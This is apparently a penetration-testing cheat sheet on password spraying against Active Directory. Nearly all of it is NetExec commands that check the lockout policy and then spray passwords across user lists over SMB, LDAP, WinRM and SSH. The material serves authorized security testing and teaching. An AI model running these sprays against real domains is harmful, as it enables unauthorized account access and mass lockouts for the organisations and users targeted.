# Password Spraying

Back to [Initial Attacks](README.md) | Related: [Username - No Password](../ad/username-no-password.md)

Password spraying tries one password across many users. Check the domain password policy and lockout threshold first.

## Check the Policy

```bash
nxc smb <DC_IP> -u '<USERNAME>' -p '<PASSWORD>' --pass-pol
```

## Single Password

```bash
nxc smb <DC_IP> -u <USERS_FILE> -p '<PASSWORD>' \
  --continue-on-success
```

## Multiple Passwords Without a Cartesian Product

```bash
nxc smb <DC_IP> -u <USERS_FILE> -p <PASSWORDS_FILE> \
  --no-bruteforce --continue-on-success
```

## Add a Delay

```bash
nxc smb <DC_IP> -u <USERS_FILE> -p '<PASSWORD>' \
  --continue-on-success --delay 5
```

## Other Protocols

```bash
nxc ldap <DC_IP> -u <USERS_FILE> -p '<PASSWORD>' --continue-on-success
nxc winrm <DC_IP> -u <USERS_FILE> -p '<PASSWORD>' --continue-on-success
nxc ssh <TARGET_IP> -u <USERS_FILE> -p '<PASSWORD>' --continue-on-success
```

A successful login is access, not necessarily privilege. Enumerate what the account can do next.
